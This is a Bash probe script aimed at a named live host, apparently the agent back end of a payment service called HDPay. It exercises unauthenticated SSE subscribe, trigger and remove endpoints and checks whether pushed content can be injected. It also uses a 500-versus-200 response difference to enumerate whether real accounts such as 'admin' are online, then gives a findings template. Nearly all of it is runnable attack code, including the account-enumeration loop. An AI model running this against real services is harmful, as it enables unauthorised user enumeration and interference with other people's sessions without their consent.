#!/usr/bin/env bash
# HDPay 代理后台 /sseApi/system/sse/** 匿名 SSE 通道探测（订阅 / 触发 / 移除 / 在线 oracle）
# 用法: bash hdpay_agent_sse_system_unauth_probe.sh [https://agent.hdpay.app]
# 合规: 只对自己生成的 canary 名字做 trigger/remove；对真实账号只做一次 online 探测（500/200 即够）。
set -u
H="${1:-https://agent.hdpay.app}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CANARY="zzq$(date +%s)$RANDOM"
say(){ printf '\n==== %s\n' "$*"; }

# ---------- 0) 路由/叶名标定 ----------
# 只有 online / unread / trigger / remove 存在；send/push/publish/... 全 404 且与随机叶名逐字同构
say "0) 叶名枚举（200/500 = 存在；404 JSON = 不存在）"
for leaf in online unread trigger remove send push publish broadcast message msg "zz_rand_$RANDOM"; do
  printf '%-14s ' "$leaf"
  curl -sS -m 8 -o /dev/null -w 'http=%{http_code} ct=%{content_type}\n' \
    --noproxy '*' -A "$UA" "$H/sseApi/system/sse/$leaf/$CANARY?eventType=ONLINE"
done

# ---------- 1) 匿名建立订阅 ----------
say "1) 匿名订阅 $CANARY（后台跑 12s）"
curl -sS -N -m 12 --noproxy '*' -A "$UA" -D "$CANARY.hdr" \
  "$H/sseApi/system/sse/online/$CANARY" > "$CANARY.sse" 2>&1 &
SUBPID=$!
sleep 3
echo "--- 响应头（关键: 200 + content-type: text/event-stream）---"
head -n 15 "$CANARY.hdr"
echo "--- 首帧（关键: retry:20000 / data:连接成功，约 31B）---"
cat "$CANARY.sse"; echo
BEFORE=$(wc -c < "$CANARY.sse")

# ---------- 2) 匿名 trigger ----------
say "2) 向同一 username 推送（期望 200 {\"code\":200,\"message\":\"SUCCESS\"}）"
time curl -sS -m 10 --noproxy '*' -A "$UA" \
  "$H/sseApi/system/sse/trigger/$CANARY?eventType=ONLINE"; echo
sleep 3
AFTER=$(wc -c < "$CANARY.sse")
echo "--- 字节变化: $BEFORE -> $AFTER（变大 = 订阅端收到新帧；不 trigger 的对照恒为 31）---"
wc -c "$CANARY.sse"; grep -c 'data:' "$CANARY.sse" || true

# ---------- 3) 内容可控性阴性对照（判定是否注入/可劫持） ----------
say "3) payload 变体（预期: 帧仍为固定「连接成功」，无 ARTEX_CANARY）"
for q in "data=ARTEX_CANARY" "message=ARTEX_CANARY" "msg=ARTEX_CANARY" \
         "content=ARTEX_CANARY" "payload=ARTEX_CANARY" "json=ARTEX_CANARY" \
         "msgtype=hint&message=ARTEX_CANARY"; do
  curl -sS -m 10 -o /dev/null --noproxy '*' -A "$UA" \
    "$H/sseApi/system/sse/trigger/$CANARY?eventType=ONLINE&$q"
done
sleep 2
if grep -q 'ARTEX_CANARY' "$CANARY.sse"; then
  echo "!! 命中 canary —— 内容可控，升级为注入面，需重新评估"
else
  echo "0 命中（符合预期：推送内容服务端固定，不可控）"
fi

# ---------- 4) 移除 ----------
say "4) 移除（DELETE；GET 该路径会 500「该方法不支持GET请求方法」）"
curl -sS -m 10 -X DELETE --noproxy '*' -A "$UA" \
  "$H/sseApi/system/sse/remove/$CANARY?eventType=ONLINE"; echo
curl -sS -m 10 -o /dev/null -w 'GET remove → http=%{http_code}\n' --noproxy '*' -A "$UA" \
  "$H/sseApi/system/sse/remove/$CANARY?eventType=ONLINE"
kill $SUBPID 2>/dev/null; wait $SUBPID 2>/dev/null

# ---------- 5) 在线状态 oracle ----------
# 真实/候选账号在线（emitter 槽位被占）→ 500「系统繁忙，请稍后再试！」
# 随机名/不存在 → 200 text/event-stream（流会挂住，靠 -m 断开）
say "5) 在线状态 oracle：500=在线/存在，200=空闲/不存在（名称大小写敏感）"
ENC_SAMPLE=$(python3 -c 'import urllib.parse;print(urllib.parse.quote("爱丽丝"))' 2>/dev/null || echo "%E7%88%B1%E4%B8%BD%E4%B8%9D")
for u in admin Sun AOAO "$ENC_SAMPLE" Admin "zzqrand$RANDOM"; do
  printf '%-24s ' "$u"
  curl -sS -m 6 --noproxy '*' -A "$UA" -o /dev/null \
    -w 'http=%{http_code} ct=%{content_type}\n' "$H/sseApi/system/sse/online/$u"
done

# ---------- 结论模板 ----------
cat <<'EOF'

判定:
  · 步骤1 首帧 + 步骤2 SUCCESS 且字节增长  →  未授权 SSE 订阅/推送成立
  · 步骤3 零 canary 命中                 →  内容不可控，不构成注入/会话劫持（影响降级）
  · 步骤5 500 vs 200 分叉                →  匿名在线状态枚举 oracle 成立
  · 影响上限：匿名在线状态枚举 + 对在线坐席的推送/移除干扰（medium）

失败常见原因:
  · 走了系统代理 → 假 200 / 假 500，必须 --noproxy '*'
  · 未加 -N / 客户端不支持 SSE → 读不到首帧
  · 把 500「系统繁忙」当成接口坏了 → 它才是「该账号在线」的判据
EOF